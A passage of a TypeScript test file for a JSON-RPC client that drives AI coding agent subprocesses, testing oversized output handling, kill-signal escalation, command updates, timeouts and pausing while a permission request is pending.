          fakeChild.killed = true;
          fakeChild.emit("exit", null, (signal ?? "SIGTERM") as NodeJS.Signals);
          fakeChild.emit("close", null, (signal ?? "SIGTERM") as NodeJS.Signals);
          return true;
        },
      });

      stdin.setEncoding("utf8");
      let buf = "";
      stdin.on("data", (chunk: string) => {
        buf += chunk;
        let nl = buf.indexOf("\n");
        while (nl !== -1) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) {
            const msg = JSON.parse(line) as { id?: number; method?: string };
            if (msg.method === "initialize") {
              stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
            } else if (msg.method === "session/new") {
              stdout.write(
                `${JSON.stringify({
                  jsonrpc: "2.0",
                  id: msg.id,
                  result: { sessionId: `s-${mode}` },
                })}\n`,
              );
            } else if (msg.method === "session/prompt") {
              if (mode === "oversized_permission") {
                // Emit an oversized session/request_permission frame (> 256 bytes)
                stdout.write(
                  `${JSON.stringify({
                    jsonrpc: "2.0",
                    id: 99,
                    method: "session/request_permission",
                    params: {
                      sessionId: `s-${mode}`,
                      toolCall: { toolCallId: "tc-big", rawInput: "x".repeat(512) },
                    },
                  })}\n`,
                );
              } else if (mode === "oversized_429_bytes") {
                // Exactly 429 bytes: must still emit ProcessCrashedError, NEVER QuotaExceededError.
                stdout.write(Buffer.from(`${"q".repeat(429)}\n`, "utf8"));
              } else {
                // Emit an unterminated newline-less stream exceeding 256 bytes
                stdout.write(Buffer.from("y".repeat(400), "utf8"));
              }
            }
          }
          nl = buf.indexOf("\n");
        }
      });

      const errors: AcpEngineError[] = [];
      const client = trackClient(
        new AcpSessionClient({
          engine: "codex",
          cwd: process.cwd(),
          maxStdoutLineLength: 256,
          onError: (err) => errors.push(err),
          spawner: () =>
            fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
        }),
      );

      await client.initialize();
      await client.newSession({ cwd: process.cwd() });

      // session/prompt with NO timeoutMs must reject promptly with ProcessCrashedError (never QuotaExceededError).
      const promptErr = await client.prompt({ prompt: "run" }).catch((err: unknown) => err);
      expect(promptErr).toBeInstanceOf(ProcessCrashedError);
      expect(promptErr).not.toBeInstanceOf(QuotaExceededError);
      expect((promptErr as Error).message).toMatch(/oversized stdout line/i);
      expect(errors).toHaveLength(1);
      expect(errors[0]).toBeInstanceOf(ProcessCrashedError);
      expect(errors[0]).not.toBeInstanceOf(QuotaExceededError);
      expect(killSignals).toEqual(["SIGTERM"]);
      expect(client.isClosed()).toBe(true);
    }

    // Also verify SIGKILL escalation still fires when the child ignores SIGTERM (even though child.killed === true).
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      const stdin = new PassThrough();
      const stdout = new PassThrough();
      const stderr = new PassThrough();
      const killSignals: Array<string | undefined> = [];
      const stubbornChild = Object.assign(new EventEmitter(), {
        stdin,
        stdout,
        stderr,
        pid: 88889,
        killed: false,
        exitCode: null as number | null,
        signalCode: null as NodeJS.Signals | null,
        kill: (signal?: string) => {
          killSignals.push(signal);
          stubbornChild.killed = true;
          if (signal === "SIGKILL") {
            stubbornChild.signalCode = "SIGKILL";
            stubbornChild.emit("exit", null, "SIGKILL");
            stubbornChild.emit("close", null, "SIGKILL");
          }
          return true;
        },
      });
      stdin.setEncoding("utf8");
      let buf = "";
      stdin.on("data", (chunk: string) => {
        buf += chunk;
        let nl = buf.indexOf("\n");
        while (nl !== -1) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) {
            const msg = JSON.parse(line) as { id?: number; method?: string };
            if (msg.method === "initialize") {
              stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
            } else if (msg.method === "session/new") {
              stdout.write(
                `${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "s-stubborn" } })}\n`,
              );
            } else if (msg.method === "session/prompt") {
              stdout.write(Buffer.from("z".repeat(400), "utf8"));
            }
          }
          nl = buf.indexOf("\n");
        }
      });

      const client = trackClient(
        new AcpSessionClient({
          engine: "codex",
          cwd: process.cwd(),
          maxStdoutLineLength: 256,
          spawner: () =>
            stubbornChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
        }),
      );
      await client.initialize();
      await client.newSession({ cwd: process.cwd() });
      await expect(client.prompt({ prompt: "run" })).rejects.toThrow(/oversized stdout line/i);
      expect(killSignals).toEqual(["SIGTERM"]);
      vi.advanceTimersByTime(3_000);
      expect(killSignals).toEqual(["SIGTERM", "SIGKILL"]);
    } finally {
      vi.useRealTimers();
    }
  });

  it("captures availableCommands on newSession/loadSession, handles available_commands_update, and resets across sessions", async () => {
    const { EventEmitter } = await import("node:events");
    const { PassThrough } = await import("node:stream");

    const stdin = new PassThrough();
    const stdout = new PassThrough();
    const stderr = new PassThrough();
    const fakeChild = Object.assign(new EventEmitter(), {
      stdin,
      stdout,
      stderr,
      pid: 77777,
      killed: false,
      kill: () => {
        fakeChild.killed = true;
        fakeChild.emit("exit", 0, null);
        fakeChild.emit("close", 0, null);
        return true;
      },
    });

    stdin.setEncoding("utf8");
    let buf = "";
    stdin.on("data", (chunk: string) => {
      buf += chunk;
      let nl = buf.indexOf("\n");
      while (nl !== -1) {
        const line = buf.slice(0, nl).trim();
        buf = buf.slice(nl + 1);
        if (line) {
          const msg = JSON.parse(line) as {
            id?: number;
            method?: string;
            params?: { sessionId?: string };
          };
          if (msg.method === "initialize") {
            stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
          } else if (msg.method === "session/new") {
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                id: msg.id,
                result: {
                  sessionId: "s-cmd-1",
                  availableCommands: [
                    {
                      name: "compact",
                      description: "Compact\ncontext",
                      input: { hint: "[focus]" },
                    },
                    { name: "$cross-review", description: "Run cross review", input: null },
                    { name: "invalid name", description: "ignored" },
                  ],
                },
              })}\n`,
            );
          } else if (msg.method === "session/load") {
            // Replayed available_commands_update emitted before session/load response
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                method: "session/update",
                params: {
                  sessionId: "s-cmd-2",
                  update: {
                    sessionUpdate: "available_commands_update",
                    availableCommands: [
                      {
                        name: "create-pr",
                        description: "Create pull request",
                        _meta: {
                          jetbrains: { air: { kind: "skill", skillPath: "/tmp/SKILL.md" } },
                        },
                      },
                    ],
                  },
                },
              })}\n`,
            );
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                id: msg.id,
                result: { sessionId: "s-cmd-2" },
              })}\n`,
            );
          }
        }
        nl = buf.indexOf("\n");
      }
    });

    const events: import("../src/index.js").AcpSessionEvent[] = [];
    const client = trackClient(
      new AcpSessionClient({
        engine: "claude",
        cwd: process.cwd(),
        onEvent: (ev) => events.push(ev),
        spawner: () =>
          fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
      }),
    );

    await client.initialize();
    await client.newSession({ cwd: process.cwd() });
    expect(client.getAvailableCommands()).toEqual([
      { name: "compact", description: "Compact context", inputHint: "[focus]" },
      { name: "$cross-review", description: "Run cross review", isSkill: true },
    ]);

    // Live available_commands_update notification
    stdout.write(
      `${JSON.stringify({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: "s-cmd-1",
          update: {
            sessionUpdate: "available_commands_update",
            availableCommands: [
              {
                name: "review",
                description: "Review changes",
                _meta: { kind: "skill" },
              },
              {
                name: "REVIEW",
                description: "Duplicate ignored",
              },
            ],
          },
        },
      })}\n`,
    );
    await new Promise((r) => setTimeout(r, 20));
    expect(client.getAvailableCommands()).toEqual([
      { name: "review", description: "Review changes", isSkill: true },
    ]);
    expect(events.some((e) => e.type === "AvailableCommandsUpdated")).toBe(true);

    // loadSession resets old commands and captures replayed available_commands_update even with suppressReplay=true
    const loadRes = await client.loadSession({ sessionId: "s-cmd-2", suppressReplay: true });
    expect(loadRes.replayedUpdateCount).toBe(1);
    expect(client.getAvailableCommands()).toEqual([
      { name: "create-pr", description: "Create pull request", isSkill: true },
    ]);
  });

  it("retains available_commands_update arriving in the same stdout chunk as session/new response", async () => {
    const { EventEmitter } = await import("node:events");
    const { PassThrough } = await import("node:stream");

    const stdin = new PassThrough();
    const stdout = new PassThrough();
    const stderr = new PassThrough();
    const fakeChild = Object.assign(new EventEmitter(), {
      stdin,
      stdout,
      stderr,
      pid: 77778,
      killed: false,
      kill: () => {
        fakeChild.killed = true;
        fakeChild.emit("exit", 0, null);
        fakeChild.emit("close", 0, null);
        return true;
      },
    });

    stdin.setEncoding("utf8");
    let buf = "";
    stdin.on("data", (chunk: string) => {
      buf += chunk;
      let nl = buf.indexOf("\n");
      while (nl !== -1) {
        const line = buf.slice(0, nl).trim();
        buf = buf.slice(nl + 1);
        if (line) {
          const msg = JSON.parse(line) as { id?: number; method?: string };
          if (msg.method === "initialize") {
            stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
          } else if (msg.method === "session/new") {
            const responseLine = JSON.stringify({
              jsonrpc: "2.0",
              id: msg.id,
              result: { sessionId: "s-cmd-same-chunk" },
            });
            const updateLine = JSON.stringify({
              jsonrpc: "2.0",
              method: "session/update",
              params: {
                sessionId: "s-cmd-same-chunk",
                update: {
                  sessionUpdate: "available_commands_update",
                  availableCommands: [{ name: "plugin:deploy", description: "Deploy via plugin" }],
                },
              },
            });
            stdout.write(`${responseLine}\n${updateLine}\n`);
          }
        }
        nl = buf.indexOf("\n");
      }
    });

    const client = trackClient(
      new AcpSessionClient({
        engine: "claude",
        cwd: process.cwd(),
        spawner: () =>
          fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
      }),
    );

    await client.initialize();
    await client.newSession({ cwd: process.cwd() });
    expect(client.getAvailableCommands()).toEqual([
      { name: "plugin:deploy", description: "Deploy via plugin" },
    ]);
  });

  it("marks timed-out RPC requests with timedOut=true without misclassifying stale stderr", async () => {
    vi.useFakeTimers();
    try {
      const { EventEmitter } = await import("node:events");
      const { PassThrough } = await import("node:stream");

      const stdin = new PassThrough();
      const stdout = new PassThrough();
      const stderr = new PassThrough();
      const fakeChild = Object.assign(new EventEmitter(), {
        stdin,
        stdout,
        stderr,
        pid: 424242,
        killed: false,
        exitCode: null as number | null,
        signalCode: null as NodeJS.Signals | null,
        kill(signal?: NodeJS.Signals) {
          fakeChild.killed = true;
          fakeChild.signalCode = signal ?? "SIGTERM";
          fakeChild.emit("exit", null, fakeChild.signalCode);
          fakeChild.emit("close", null, fakeChild.signalCode);
          return true;
        },
      });

      let buf = "";
      stdin.on("data", (chunk: Buffer) => {
        buf += chunk.toString("utf8");
        let nl = buf.indexOf("\n");
        while (nl >= 0) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) {
            const msg = JSON.parse(line) as { id?: number; method?: string };
            if (msg.method === "initialize") {
              stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
            } else if (msg.method === "session/new") {
              stdout.write(
                `${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "s-timeout" } })}\n`,
              );
            } else if (msg.method === "session/prompt") {
              stderr.write("warning: previous 429 quota exceeded notice\n");
            }
          }
          nl = buf.indexOf("\n");
        }
      });

      const client = trackClient(
        new AcpSessionClient({
          engine: "antigravity",
          cwd: process.cwd(),
          spawner: () =>
            fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
        }),
      );
      await client.initialize();
      await client.newSession({ cwd: process.cwd() });

      const promptPromise = client.prompt({ prompt: "hang", timeoutMs: 500 });
      const rejection = promptPromise.catch((err: unknown) => err);
      await vi.advanceTimersByTimeAsync(500);
      const err = await rejection;
      expect(err).toBeInstanceOf(TimeoutError);
      expect(err).toMatchObject({
        kind: "TimeoutError",
        timedOut: true,
        message: expect.stringMatching(
          /No response from antigravity for 0\.5 seconds\. elapsedSinceLastActivityMs=\d+ totalElapsedMs=\d+/,
        ),
      });
      stdin.removeAllListeners("data");
      const fixed = client
        .newSession({ cwd: process.cwd(), timeoutMs: 500 })
        .catch((error: unknown) => error);
      await vi.advanceTimersByTimeAsync(500);
      expect(await fixed).toMatchObject({
        kind: "TimeoutError",
        message: expect.stringContaining("elapsedSinceLastActivityMs=500 totalElapsedMs=500"),
      });
    } finally {
      vi.useRealTimers();
    }
  });

  it("escalates close() from SIGTERM to SIGKILL even after child.killed is set, unless escalateSigkill=false", async () => {
    vi.useFakeTimers();
    try {
      const { EventEmitter } = await import("node:events");
      const { PassThrough } = await import("node:stream");

      const makeStubbornClient = () => {
        const stdin = new PassThrough();
        const stdout = new PassThrough();
        const stderr = new PassThrough();
        const signals: NodeJS.Signals[] = [];
        const child = Object.assign(new EventEmitter(), {
          stdin,
          stdout,
          stderr,
          pid: 424243,
          killed: false,
          exitCode: null as number | null,
          signalCode: null as NodeJS.Signals | null,
          kill(signal: NodeJS.Signals = "SIGTERM") {
            signals.push(signal);
            child.killed = true;
            if (signal === "SIGKILL") {
              child.signalCode = "SIGKILL";
              child.emit("exit", null, "SIGKILL");
              child.emit("close", null, "SIGKILL");
            }
            return true;
          },
        });
        stdin.on("data", (chunk: Buffer) => {
          const msg = JSON.parse(chunk.toString("utf8").trim()) as { id?: number; method?: string };
          if (msg.method === "initialize") {
            stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
          }
        });
        const client = new AcpSessionClient({
          engine: "antigravity",
          cwd: process.cwd(),
          spawner: () => child as unknown as ReturnType<typeof import("node:child_process").spawn>,
        });
        return { client, signals };
      };

      const defaultEsc = makeStubbornClient();
      await defaultEsc.client.initialize();
      const closeDefault = defaultEsc.client.close({ timeoutMs: 400 });
      await vi.advanceTimersByTimeAsync(100);
      expect(defaultEsc.signals).toEqual(["SIGTERM"]);
      await vi.advanceTimersByTimeAsync(300);
      await closeDefault;
      expect(defaultEsc.signals).toEqual(["SIGTERM", "SIGKILL"]);

      const skipEsc = makeStubbornClient();
      await skipEsc.client.initialize();
      const closeSkip = skipEsc.client.close({ timeoutMs: 400, escalateSigkill: false });
      await vi.advanceTimersByTimeAsync(400);
      await closeSkip;
      expect(skipEsc.signals).toEqual(["SIGTERM"]);
    } finally {
      vi.useRealTimers();
    }
  });

  it("resets prompt inactivity on session, vendor, quota and external activity and pauses during approval", async () => {
    vi.useFakeTimers();
    try {
      const { EventEmitter } = await import("node:events");
      const { PassThrough } = await import("node:stream");

      const stdin = new PassThrough();
      const stdout = new PassThrough();
      const stderr = new PassThrough();
      const fakeChild = Object.assign(new EventEmitter(), {
        stdin,
        stdout,
        stderr,
        pid: 424244,
        killed: false,
        exitCode: null as number | null,
        signalCode: null as NodeJS.Signals | null,
        kill(signal: NodeJS.Signals = "SIGTERM") {
          fakeChild.killed = true;
          fakeChild.signalCode = signal;
          fakeChild.emit("exit", null, signal);
          fakeChild.emit("close", null, signal);
          return true;
        },
      });

      let buf = "";
      stdin.on("data", (chunk: Buffer) => {
        buf += chunk.toString("utf8");
        let nl = buf.indexOf("\n");
        while (nl >= 0) {
          const line = buf.slice(0, nl).trim();
          buf = buf.slice(nl + 1);
          if (line) {
            const msg = JSON.parse(line) as { id?: number; method?: string };
            if (msg.method === "initialize") {
              stdout.write(`${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: {} })}\n`);
            } else if (msg.method === "session/new") {
              stdout.write(
                `${JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "s-active" } })}\n`,
              );
            }
          }
          nl = buf.indexOf("\n");
        }
      });

      const client = trackClient(
        new AcpSessionClient({
          engine: "antigravity",
          cwd: process.cwd(),
          spawner: () =>
            fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
        }),
      );
      let permissionRequestId: string | null = null;
      client.onEvent((event) => {
        if (event.type === "PermissionRequested") {
          permissionRequestId = event.requestId;
        }
      });

      await client.initialize();
      await client.newSession({ cwd: process.cwd() });

      let settledError: unknown = null;
      const promptPromise = client.prompt({ prompt: "long work", timeoutMs: 500 }).catch((err) => {
        settledError = err;
        return err;
      });

      // Activity resets the inactivity timer beyond the original 500ms window.
      await vi.advanceTimersByTimeAsync(400);
      stdout.write(
        `${JSON.stringify({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: "s-active",
            update: {
              sessionUpdate: "agent_message_chunk",
              content: { type: "text", text: "still working..." },
            },
          },
        })}\n`,
      );
      await vi.advanceTimersByTimeAsync(400);
      expect(settledError).toBeNull();

      for (const message of [
        { method: "_x.ai/settings/update" },
        { method: "_vendor/request", id: "vendor-1" },
        { method: "quota/status_update", params: { pools: [] } },
      ]) {
        stdout.write(`${JSON.stringify({ jsonrpc: "2.0", ...message })}\n`);
        await vi.advanceTimersByTimeAsync(499);
        expect(settledError, message.method).toBeNull();
      }

      client.recordExternalActivity();
      await vi.advanceTimersByTimeAsync(499);
      expect(settledError).toBeNull();
      client.recordExternalActivity("s-active");
      await vi.advanceTimersByTimeAsync(499);
      expect(settledError).toBeNull();

      // Pending human permission pauses the timer indefinitely until resolved.
      stdout.write(
        `${JSON.stringify({
          jsonrpc: "2.0",
          id: "perm-1",
          method: "session/request_permission",
          params: {
            sessionId: "s-active",
            toolCall: { title: "Run tool", kind: "execute" },
            options: [{ optionId: "allow_once", kind: "allow_once", name: "Allow" }],
          },
        })}\n`,
      );
      await vi.advanceTimersByTimeAsync(5_000);
      expect(settledError).toBeNull();
      expect(permissionRequestId).toBe("perm-1");

      // Once resolved, silence resumes the inactivity timeout.
      expect(client.resolvePermission("perm-1", { decision: "approved" })).toBe(true);
      await vi.advanceTimersByTimeAsync(499);
      expect(settledError).toBeNull();

      client.recordExternalActivity("other-session");
      await vi.advanceTimersByTimeAsync(1);
      const err = await promptPromise;
      expect(err).toBeInstanceOf(TimeoutError);
      expect(err).toMatchObject({
        timedOut: true,
        message: expect.stringMatching(/elapsedSinceLastActivityMs=500 totalElapsedMs=\d{4,}/),
      });
    } finally {
      vi.useRealTimers();
    }
  });

  it("carries rawInput populated by tool_call_update when initial tool_call had empty rawInput", async () => {
    const { EventEmitter } = await import("node:events");
    const { PassThrough } = await import("node:stream");

    const stdin = new PassThrough();
    const stdout = new PassThrough();
    const stderr = new PassThrough();
    const fakeChild = Object.assign(new EventEmitter(), {
      stdin,
      stdout,
      stderr,
      pid: 99999,
      killed: false,
      exitCode: null as number | null,
      signalCode: null as NodeJS.Signals | null,
      kill(signal: NodeJS.Signals = "SIGTERM") {
        fakeChild.killed = true;
        fakeChild.signalCode = signal;
        fakeChild.emit("exit", null, signal);
        fakeChild.emit("close", null, signal);
        return true;
      },
    });
    let buf = "";
    stdin.on("data", (chunk: Buffer) => {
      buf += chunk.toString("utf8");
      let nl = buf.indexOf("\n");
      while (nl >= 0) {
        const line = buf.slice(0, nl).trim();
        buf = buf.slice(nl + 1);
        if (line) {
          const msg = JSON.parse(line) as { id?: number; method?: string };
          if (msg.method === "initialize") {
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                id: msg.id,
                result: { protocolVersion: 1, agentCapabilities: {} },
              })}\n`,
            );
          } else if (msg.method === "session/new") {
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                id: msg.id,
                result: { sessionId: "s-rawinput" },
              })}\n`,
            );
          } else if (msg.method === "session/prompt") {
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                method: "session/update",
                params: {
                  sessionId: "s-rawinput",
                  update: {
                    sessionUpdate: "tool_call",
                    toolCallId: "tc-empty",
                    title: "Terminal: {}",
                    kind: "execute",
                    status: "in_progress",
                    rawInput: {},
                  },
                },
              })}\n`,
            );
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                method: "session/update",
                params: {
                  sessionId: "s-rawinput",
                  update: {
                    sessionUpdate: "tool_call_update",
                    toolCallId: "tc-empty",
                    status: "in_progress",
                    rawInput: { command: "git status" },
                  },
                },
              })}\n`,
            );
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                method: "session/update",
                params: {
                  sessionId: "s-rawinput",
                  update: {
                    sessionUpdate: "tool_call_update",
                    toolCallId: "tc-empty",
                    status: "completed",
                    rawOutput: { exitCode: 0 },
                  },
                },
              })}\n`,
            );
            stdout.write(
              `${JSON.stringify({
                jsonrpc: "2.0",
                id: msg.id,
                result: { stopReason: "end_turn" },
              })}\n`,
            );
          }
        }
        nl = buf.indexOf("\n");
      }
    });

    const client = trackClient(
      new AcpSessionClient({
        engine: "claude",
        cwd: process.cwd(),
        spawner: () =>
          fakeChild as unknown as ReturnType<typeof import("node:child_process").spawn>,
      }),
    );
    const events: Array<{ type: string; rawInput?: unknown; status?: string }> = [];
    client.onEvent((event) => {
      if (
        event.type === "ToolCallStarted" ||
        event.type === "ToolCallUpdated" ||
        event.type === "ToolCallCompleted"
      ) {
        events.push({
          type: event.type,
          ...(event.rawInput !== undefined ? { rawInput: event.rawInput } : {}),
          ...(event.status !== undefined ? { status: event.status } : {}),
        });
      }
    });

    await client.initialize();
    await client.newSession({ cwd: process.cwd() });
    await client.prompt({ prompt: "run git status" });

    expect(events).toEqual([
      { type: "ToolCallStarted", rawInput: {}, status: "in_progress" },
      { type: "ToolCallUpdated", rawInput: { command: "git status" }, status: "in_progress" },
      { type: "ToolCallCompleted", rawInput: { command: "git status" }, status: "completed" },
    ]);
  });
});
